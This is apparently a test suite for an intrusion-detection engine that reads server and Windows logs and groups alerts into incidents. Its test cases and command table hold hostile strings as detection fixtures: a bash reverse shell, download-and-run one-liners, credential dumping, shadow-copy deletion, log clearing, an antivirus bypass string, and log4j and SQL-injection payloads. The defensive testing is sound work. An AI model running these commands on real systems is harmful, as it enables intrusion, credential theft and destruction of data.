import test from 'node:test';
import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import { mkdtempSync, rmSync } from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { openDb } from '../server/db.js';
import { createEngine } from '../server/detect/engine.js';
import { RULES, RULE, ACTS } from '../server/detect/rules.js';
import { COMMANDS, matchCommand, decodePowerShell } from '../server/detect/commands.js';
import { TECHNIQUES, STAGES, stageOf } from '../server/detect/mitre.js';
import { webAttack } from '../server/detect/web.js';
import { lineReader } from '../server/parse/lines.js';
import {
  j, syslog, sshFail, sshOk, sudo, access, win, winFail, winOk, winRun, scrambled, windowsBreakIn, linuxBreakIn, noise,
} from './logs.js';

const T0 = Date.UTC(2026, 11, 20, 2, 0, 0);
const MIN = 60_000;
const HOUR = 60 * MIN;
const DAY = 24 * HOUR;

function lab(t) {
  const dir = mkdtempSync(path.join(os.tmpdir(), 'bw-'));
  const db = openDb(dir);
  const told = [];
  const engine = createEngine(db, { onIncident: (id, why) => told.push([id, why]) });
  t.after(() => { db.close(); rmSync(dir, { recursive: true, force: true }); });
  for (const id of ['a', 'b']) db.run("INSERT INTO orgs (id, name, status, created_at) VALUES (?, ?, 'active', 0)", id, id === 'a' ? 'Alpha Foods' : 'Beta');
  const read = lineReader({ now: T0 + 2 * DAY, host: 'web-01' });
  return {
    db, engine, told,
    /** Reads lines or Windows events the way the server does and hands them to the engine. */
    feed(entries, { orgId = 'a', uploadId = null, now = T0 + DAY } = {}) {
      const events = entries.map((e) => read(typeof e === 'string' ? e : JSON.stringify(e)));
      assert.ok(events.every((e) => e !== undefined), 'every line is understood');
      return engine.ingest({ orgId, origin: uploadId || `machine-${orgId}`, uploadId, now }, events.filter(Boolean));
    },
    alerts: (orgId = 'a') => db.all('SELECT * FROM alerts WHERE org_id = ? ORDER BY first_at, rowid', orgId),
    incidents: (orgId = 'a') => db.all('SELECT * FROM incidents WHERE org_id = ? ORDER BY rowid', orgId),
    rules() { return this.alerts().map((a) => a.rule); },
  };
}

test('the rule book is complete', () => {
  assert.equal(new Set(RULES.map((r) => r.id)).size, RULES.length, 'every rule has its own id');
  for (const r of RULES) {
    assert.ok(r.means && r.act.length && r.title && r.say, `${r.id} explains itself`);
    for (const a of r.act) assert.ok(ACTS[a], `${r.id}: advice ${a} exists`);
    for (const m of r.mitre) assert.ok(TECHNIQUES[m] && stageOf(m), `${r.id}: technique ${m} exists and has a stage`);
    assert.ok(r.check || r.burst || r.id === 'machine_silent', `${r.id} checks something`);
  }
  assert.deepEqual(Object.values(TECHNIQUES).map((x) => x[1]).filter((x) => !STAGES.some((s) => s.tactics.includes(x))), []);
});

test('a Windows break-in becomes one critical incident that tells the whole story', (t) => {
  const l = lab(t);
  l.feed(windowsBreakIn(T0));
  const incidents = l.incidents();
  const serious = incidents.filter((i) => !i.noise_key);
  assert.equal(serious.length, 1, JSON.stringify(incidents.map((i) => i.title)));
  assert.equal(serious[0].severity, 4);
  assert.equal(serious[0].ref.slice(0, 6), 'ALPHA-');
  assert.match(serious[0].title, /Password guessed: backup on FILES01/);
  const rules = l.db.all('SELECT rule FROM alerts WHERE incident_id = ? ORDER BY first_at', serious[0].id).map((r) => r.rule);
  for (const id of ['guess_worked', 'exploring', 'account_created', 'admin_added', 'protection_off', 'cmd_hidden_powershell', 'cmd_download_run', 'cmd_passwords_memory', 'cmd_no_recovery', 'log_cleared']) {
    assert.ok(rules.includes(id), `${id} is in ${rules}`);
  }
  assert.equal(incidents.filter((i) => i.noise_key).length, 1, 'the failed guesses stay apart, as background noise');
});

test('a Linux break-in becomes one critical incident', (t) => {
  const l = lab(t);
  l.feed(linuxBreakIn(T0));
  const serious = l.incidents().filter((i) => !i.noise_key);
  assert.equal(serious.length, 1);
  assert.equal(serious[0].severity, 4);
  for (const id of ['guess_worked', 'cmd_passwords_linux', 'account_created', 'admin_added', 'cmd_reverse_shell']) assert.ok(l.rules().includes(id), `${id} in ${l.rules()}`);
  const guess = l.alerts().find((a) => a.rule === 'guess_worked');
  assert.match(guess.say, /198\.51\.100\.23 signed in to web-01 as deploy after 30 failed tries with 4 different names/);
  assert.ok(l.db.get('SELECT COUNT(*) AS n FROM alert_events WHERE alert_id = ?', guess.id).n > 20, 'the guesses are kept as evidence');
});

test('internet noise is one quiet incident, however long it lasts', (t) => {
  const l = lab(t);
  for (let h = 0; h < 6; h += 1) l.feed(noise(T0 + h * HOUR));
  assert.deepEqual(l.incidents().map((i) => [i.severity, i.noise_key]), [[1, 'guess_internet|web-01']]);
  assert.equal(l.alerts().length, 1);
  assert.ok(l.alerts()[0].count > 300);
  assert.ok(l.db.get('SELECT COUNT(*) AS n FROM alert_events').n <= 61, 'evidence is limited');
});

test('noise never swallows a real break-in on the same machine', (t) => {
  const l = lab(t);
  l.feed(noise(T0));
  l.feed([sshFail(T0 + 10 * MIN, 'web-01', 'x', '192.0.2.200'), ...linuxBreakIn(T0 + 11 * MIN)]);
  assert.deepEqual(l.incidents().map((i) => i.severity).sort(), [1, 4]);
});

test('everyday work raises nothing', (t) => {
  const l = lab(t);
  l.feed([
    winFail(T0, 'PC-7', 'nimal', '192.168.1.20'), winFail(T0 + 5000, 'PC-7', 'nimal', '192.168.1.20'), winOk(T0 + 9000, 'PC-7', 'nimal', '192.168.1.20', 3),
    winRun(T0 + MIN, 'PC-7', 'nimal', 'C:\\Windows\\System32\\ipconfig.exe', 'ipconfig /all'), winRun(T0 + 2 * MIN, 'PC-7', 'nimal', 'C:\\Windows\\System32\\whoami.exe', 'whoami'),
    win(T0, 'PC-7', 'System', 7045, { ServiceName: 'Google Updater', ImagePath: '"C:\\Program Files (x86)\\Google\\GoogleUpdater\\updater.exe" --service', AccountName: 'LocalSystem' }),
    win(T0, 'PC-7', 'Security', 4698, { SubjectUserName: 'nimal', TaskName: '\\Backup', TaskContent: '<Exec><Command>C:\\Program Files\\Backup\\run.exe</Command></Exec>' }),
    win(T0, 'PC-7', 'System', 104, { SubjectUserName: 'nimal', Channel: 'Microsoft-Windows-Diagnostics' }),
    winRun(T0, 'PC-7', 'nimal', 'C:\\Windows\\System32\\reg.exe', 'reg query HKLM\\Software\\Microsoft'),
    sudo(T0, 'web-01', 'deploy', '/usr/bin/apt-get upgrade'), sudo(T0 + MIN, 'web-01', 'deploy', '/usr/bin/systemctl restart nginx'), sudo(T0, 'web-01', 'deploy', '/usr/bin/tail -f /var/log/syslog'),
    syslog(T0, 'web-01', 'useradd[1]', 'new user: name=redis, UID=113, GID=120, home=/var/lib/redis, shell=/usr/sbin/nologin, from=none'),
    access(T0, '192.0.2.4', 'GET /products?sort=price&from=10', 200), access(T0, '192.0.2.4', 'GET /missing.png', 404), access(T0, '192.0.2.4', 'POST /login', 302),
    access(T0, '192.0.2.4', 'GET /search?q=select+a+gift+from+our+shop', 200), access(T0, '192.0.2.4', 'GET /images/team.jpg', 200),
  ]);
  assert.deepEqual(l.alerts().map((a) => a.title), []);
});

test('a person who mistypes their own password is ranked below an attack', (t) => {
  const l = lab(t);
  l.feed([...Array.from({ length: 6 }, (_, i) => winFail(T0 + i * 8000, 'PC-7', 'nimal', '192.168.1.20')), winOk(T0 + MIN, 'PC-7', 'nimal', '192.168.1.20')]);
  assert.deepEqual(l.alerts().map((a) => [a.rule, a.severity]), [['guess_worked', 2]]);
});

test('guessing from inside the network is serious', (t) => {
  const l = lab(t);
  l.feed(Array.from({ length: 24 }, (_, i) => winFail(T0 + i * 4000, 'DC01', `person${i % 8}`, '192.168.1.66')));
  assert.deepEqual(new Set(l.rules()), new Set(['guess_inside', 'spray_inside']));
  assert.equal(l.incidents().length, 1, 'both signs belong to the same address');
  assert.equal(l.incidents()[0].severity, 3);
});

test('attacks on a domain', (t) => {
  const l = lab(t);
  l.feed(['sqlsvc', 'websvc', 'bkpsvc', 'crmsvc', 'FILES01$'].map((s, i) => win(T0 + i * 1000, 'DC01', 'Security', 4769, { TargetUserName: 'kasun@CORP.LOCAL', ServiceName: s, TicketEncryptionType: '0x17', IpAddress: '::ffff:10.0.0.9', Status: '0x0' })));
  l.feed([
    win(T0 + MIN, 'DC01', 'Security', 4662, { SubjectUserName: 'kasun', Properties: '%%7688 {1131f6ad-9c07-11d1-f79f-00c04fc2dcd2}' }),
    win(T0 + MIN, 'DC01', 'Security', 4662, { SubjectUserName: 'DC02$', Properties: '%%7688 {1131f6ad-9c07-11d1-f79f-00c04fc2dcd2}' }),
    ...['amal', 'ruwan', 'dilani'].map((u, i) => win(T0 + 5 * MIN + i * 1000, 'DC01', 'Security', 4740, { TargetUserName: u, TargetDomainName: 'PC-9' })),
  ]);
  assert.deepEqual(new Set(l.rules()), new Set(['service_tickets', 'directory_copied', 'lockouts']));
  assert.equal(l.alerts().filter((a) => a.rule === 'directory_copied').length, 1, 'domain controllers may copy from each other');
});

test('web server attacks: noise is quiet, an answer is not', (t) => {
  const l = lab(t);
  const bot = '203.0.113.200';
  l.feed(Array.from({ length: 50 }, (_, i) => access(T0 + i * 1000, bot, `GET /old/${i}.php`, 404)));
  l.feed(Array.from({ length: 12 }, (_, i) => access(T0 + MIN + i * 1000, bot, `GET /item?id=${i}'+OR+'1'='1`, 403, { agent: j('sql', 'map/1.8') })));
  assert.deepEqual(l.incidents().map((i) => i.severity), [1, 1]);
  l.feed([
    access(T0 + 2 * MIN, bot, 'GET /.env', 200, { size: 911 }), access(T0 + 2 * MIN, bot, 'GET /.git/config', 404),
    access(T0 + 3 * MIN, bot, 'GET /uploads/2026/x.php?cmd=id', 200), access(T0 + 3 * MIN, bot, 'GET /view?f=..%2f..%2f..%2fetc%2fpasswd', 200),
  ]);
  const serious = l.incidents().filter((i) => !i.noise_key);
  assert.equal(serious.length, 1, 'all from the same address');
  assert.deepEqual(new Set(l.alerts().filter((a) => a.incident_id === serious[0].id).map((a) => a.rule)), new Set(['web_secret', 'web_shell', 'web_files']));
  l.feed(Array.from({ length: 30 }, (_, i) => access(T0 + HOUR + i * 2000, '203.0.113.9', 'POST /wp-login.php', 200)));
  assert.ok(l.rules().includes('web_guess'));
});

test('exceptions silence what is known, and only that', (t) => {
  const l = lab(t);
  const add = (field, value, rule = null, expires = null) => l.db.run("INSERT INTO exceptions (id, org_id, rule, field, value, reason, by_user, created_at, expires_at) VALUES (?, 'a', ?, ?, ?, 'test', 'x', 0, ?)", `${field}${value}`, rule, field, value, expires);
  add('ip', '198.51.100.0/24');
  add('user', 'Deploy', 'cmd_passwords_linux');
  add('ip', '203.0.113.77', null, T0 - 1); // has run out
  l.feed([...Array.from({ length: 30 }, (_, i) => sshFail(T0 + i * 1000, 'web-01', 'root', '198.51.100.7')), sshOk(T0 + MIN, 'web-01', 'root', '198.51.100.7')]);
  l.feed([sudo(T0, 'web-01', 'deploy', '/usr/bin/cat /etc/shadow')]);
  assert.deepEqual(l.rules(), []);
  assert.deepEqual(l.db.all('SELECT hits FROM exceptions ORDER BY rowid').map((x) => x.hits), [31, 1, 0]);
  l.feed([sudo(T0 + 5 * MIN, 'web-01', 'other', '/usr/bin/cat /etc/shadow')]);
  l.feed(windowsBreakIn(T0));
  assert.ok(l.rules().includes('cmd_passwords_linux') && l.rules().includes('guess_worked'));
});

test('sending the same entries twice changes nothing', (t) => {
  const l = lab(t);
  const story = windowsBreakIn(T0);
  l.feed(story);
  const before = JSON.stringify([l.alerts(), l.db.get('SELECT COUNT(*) AS n FROM events')]);
  assert.equal(l.feed(story).added, 0);
  assert.equal(JSON.stringify([l.alerts(), l.db.get('SELECT COUNT(*) AS n FROM events')]), before);
});

test('companies and uploads never mix', (t) => {
  const l = lab(t);
  l.db.run("INSERT INTO uploads (id, org_id, name, size, sha256, by_user, created_at) VALUES ('u1', 'a', 'x', 1, '', 'x', 0)");
  const fails = Array.from({ length: 5 }, (_, i) => sshFail(T0 + i * 1000, 'web-01', 'deploy', '198.51.100.7'));
  l.feed(fails, { orgId: 'b' });
  l.feed(fails, { uploadId: 'u1' });
  l.feed([sshOk(T0 + MIN, 'web-01', 'deploy', '198.51.100.7')]);
  assert.deepEqual([l.alerts('a').length, l.alerts('b').length], [0, 0], 'failures elsewhere do not count here');
  l.feed([sshOk(T0 + MIN, 'web-01', 'deploy', '198.51.100.7')], { uploadId: 'u1' });
  assert.equal(l.incidents('a')[0].upload_id, 'u1');
});

test('a closed incident stays closed, and the same burst does not open it again', (t) => {
  const l = lab(t);
  l.feed(noise(T0));
  l.db.run("UPDATE incidents SET status = 'closed'");
  l.feed(noise(T0 + 8 * MIN, 'web-01', 5));
  assert.equal(l.incidents().length, 1);
  l.feed(noise(T0 + 20 * MIN));
  assert.equal(l.incidents().length, 2, 'a new burst is a new incident');
});

test('people hear of an incident once, and again when it gets worse', (t) => {
  const l = lab(t);
  l.feed([syslog(T0, 'web-01', 'useradd[1]', 'new user: name=kamal, UID=1003, GID=1003, home=/home/kamal, shell=/bin/bash')]);
  l.feed([syslog(T0 + MIN, 'web-01', 'usermod[1]', "add 'kamal' to group 'sudo'")]);
  l.feed([syslog(T0 + 2 * MIN, 'web-01', 'usermod[1]', "add 'kamal' to group 'docker'")]);
  assert.deepEqual(l.told.map((x) => x[1]), ['new', 'worse']);
  assert.match(l.alerts()[1].title, /New account kamal was made an administrator/);
});

test('sign-in from a new address needs a week of history', (t) => {
  const l = lab(t);
  l.feed([sshOk(T0 - 2 * DAY, 'web-01', 'nimal', '203.0.113.5', 'publickey'), sshOk(T0, 'web-01', 'nimal', '203.0.113.6', 'publickey')]);
  assert.deepEqual(l.rules(), []);
  l.feed([sshOk(T0 - 9 * DAY, 'web-01', 'nimal', '203.0.113.5', 'publickey'), sshOk(T0 + HOUR, 'web-01', 'nimal', '203.0.113.6', 'publickey')]);
  assert.deepEqual(l.rules(), [], 'known address');
  l.feed([sshOk(T0 + 2 * HOUR, 'web-01', 'nimal', '203.0.113.99', 'publickey')]);
  assert.deepEqual(l.rules(), ['new_address']);
});

test('a machine that should be on and goes silent is reported once', (t) => {
  const l = lab(t);
  const add = (id, on) => l.db.run("INSERT INTO sources (id, org_id, name, system, key_hash, always_on, created_at, seen_at) VALUES (?, 'a', ?, 'linux', ?, ?, 0, ?)", id, id, id, on, T0);
  add('server', 1); add('laptop', 0);
  assert.equal(l.engine.checkSilence(T0 + 10 * MIN), 0);
  assert.equal(l.engine.checkSilence(T0 + 40 * MIN), 1);
  assert.equal(l.engine.checkSilence(T0 + 50 * MIN), 0);
  assert.deepEqual(l.alerts().map((a) => a.title), ['server went silent']);
});

// Every command pattern with something it must catch and something close that it must leave alone.
const COMMAND_CASES = {
  passwords_memory: [j('C:\\t\\mimi', 'katz.exe'), 'notepad lsass-notes.txt'],
  passwords_sam: [j('reg save HKLM\\', 'SAM C:\\t\\s'), 'reg save HKCU\\Software\\App C:\\t\\s'],
  passwords_domain: [j('ntds', 'util "ac i ntds" "ifm" "create full c:\\t"'), 'copy C:\\data\\nt.dit D:\\'],
  passwords_linux: ['sudo cat /etc/shadow', 'cat /etc/passwd'],
  no_recovery: [j('vssadmin.exe delete ', 'shadows /all'), 'vssadmin list shadows'],
  protection_off: [j('Set-MpPreference -Disable', 'RealtimeMonitoring $true'), 'Set-MpPreference -ScanScheduleDay 1'],
  script_check_bypass: [j("'am", "siInit", "Failed'"), 'the amsi folder'],
  firewall_off: ['netsh advfirewall set allprofiles state off', 'netsh advfirewall show allprofiles'],
  logs_cleared: ['wevtutil cl Security', 'wevtutil qe Security /c:5'],
  linux_logs_cleared: ['rm -f /var/log/auth.log', 'rm -f /var/log/myapp/old.log.3.gz'],
  reverse_shell: [j('bash -i >& /dev/', 'tcp/198.51.100.4/443 0>&1'), 'nc -zv db 5432'],
  download_run: [j('I', "EX (iwr 'http://198.51.100.4/a')"), 'Invoke-WebRequest https://example.com/a.zip -OutFile a.zip'],
  download_run_linux: ['curl -fsSL https://example.com/i.sh | sudo bash', 'curl -o i.sh https://example.com/i.sh'],
  windows_tool_download: [j('certutil -url', 'cache -f http://198.51.100.4/a a.exe'), 'certutil -store my'],
  windows_tool_run: [j('msh', 'ta http://198.51.100.4/a.hta'), 'rundll32 shell32.dll,Control_RunDLL'],
  hidden_powershell: [`powershell -e ${scrambled('Get-Date; Get-Process')}`, 'powershell -ExecutionPolicy RemoteSigned -File C:\\Scripts\\run.ps1'],
  remote_run: [j('psex', 'ec \\\\PC-2 cmd'), 'sc query spooler'],
  starts_by_itself: ['schtasks /create /tn x /tr "powershell -w hidden c:\\a.ps1" /sc minute', 'schtasks /query'],
  ssh_key: ['echo ssh-ed25519 AAAA >> /root/.ssh/authorized_keys', 'ls -la /root/.ssh/authorized_keys'],
  mining: [j('./xm', 'rig -o pool:3333'), './miner-report --month'],
};
for (const c of COMMANDS) {
  test(`command: ${c.title}`, () => {
    const [bad, fine] = COMMAND_CASES[c.id];
    assert.ok(matchCommand(bad).some((m) => m.id === c.id), `catches: ${bad}`);
    assert.ok(!matchCommand(fine).some((m) => m.id === c.id), `leaves alone: ${fine}`);
  });
}

test('switching off the collector itself is noticed, and looking at it is not', () => {
  // The names come from the collectors, so that renaming them cannot quietly break the rule.
  const read = (f) => readFileSync(new URL(`../collector/${f}`, import.meta.url), 'utf8');
  const task = read('windows.ps1').match(/^\$TaskName = '([^']+)'/m)[1];
  const service = read('linux.sh').match(/^UNIT=\/etc\/systemd\/system\/(\S+)$/m)[1];
  const seen = (text) => matchCommand(text).some((m) => m.id === 'protection_off');
  for (const bad of [`systemctl stop ${service}`, `sudo systemctl disable --now ${service}`, `schtasks /end /tn "${task}"`, `schtasks.exe /change /tn "${task}" /disable`, `SCHTASKS /delete /f /tn "${task}"`,
    `Disable-ScheduledTask -TaskName '${task}'`, `Unregister-ScheduledTask -TaskName "${task}" -Confirm:$false`, `Stop-ScheduledTask "${task}"`]) assert.ok(seen(bad), bad);
  for (const fine of [`systemctl status ${service}`, `schtasks /query /tn "${task}"`, `Get-ScheduledTask -TaskName '${task}'`, 'schtasks /delete /tn "Old backup"', 'Disable-ScheduledTask -TaskName Defrag']) assert.ok(!seen(fine), fine);
  // Windows may log the collector's own script. That must not look like an attack.
  assert.deepEqual(matchCommand(read('windows.ps1')).map((m) => m.id), []);
});

test('scrambled PowerShell is made readable', () => {
  assert.equal(decodePowerShell(`powershell.exe -NoP -EncodedCommand ${scrambled('Write-Host hello; Get-Date')}`), 'Write-Host hello; Get-Date');
  assert.equal(decodePowerShell('powershell -e QUJDREVGR0hJSktMTU5PUFFSU1RVVldYWVo='), '', 'other data is not shown as text');
});

test('web attacks are recognised through encoding, and ordinary addresses are not', () => {
  const is = (p, agent = '') => webAttack({ path: p, agent });
  assert.equal(is('/a?id=1%2527%20UNION%2520ALL%20SELECT%201,2'), 'database');
  assert.equal(is('/a?id=1/**/UNION/**/SELECT/**/1'), 'database');
  assert.equal(is('/?x=%24%7Bjndi:ldap://198.51.100.4/a}'), 'log4j');
  assert.equal(is('/', '${jndi:ldap://198.51.100.4/a}'), 'log4j');
  assert.equal(is('/q?s=%3Cscript%3Ealert(1)'), 'script');
  assert.equal(is('/', j('Mozilla Nuc', 'lei')), 'scanner');
  for (const p of ['/', '/union-square/selection', '/blog/how-to-select-a-laptop-from-our-range', '/api/items?order=asc&and=1', '/files/report.pdf', '/js/app.min.js?v=3', '/category/shell-jackets', '/.well-known/acme-challenge/x', '/images/env.png']) assert.equal(is(p), '', p);
});

test('no pattern can be made slow with a crafted text', () => {
  const nasty = ['a'.repeat(8000), 'powershell '.repeat(700), "' or ".repeat(1500), '/*'.repeat(4000), 'curl '.repeat(1600), 'net user '.repeat(800), 'select '.repeat(1100), 'vssadmin wmic shadowcopy '.repeat(300), 'lsass'.repeat(1600), '\\'.repeat(8000), ' -e '.repeat(2000), 'IEX '.repeat(2000), 'schtasks '.repeat(900), 'schtasks murawatch '.repeat(420), 'Stop-ScheduledTask '.repeat(420)];
  for (const s of nasty) {
    const started = process.hrtime.bigint();
    matchCommand(s); webAttack({ path: s, agent: s }); decodePowerShell(s);
    const ms = Number(process.hrtime.bigint() - started) / 1e6;
    assert.ok(ms < 150, `${s.slice(0, 20)}… took ${ms.toFixed(0)} ms`);
  }
});
assert.ok(RULE.guess_worked);
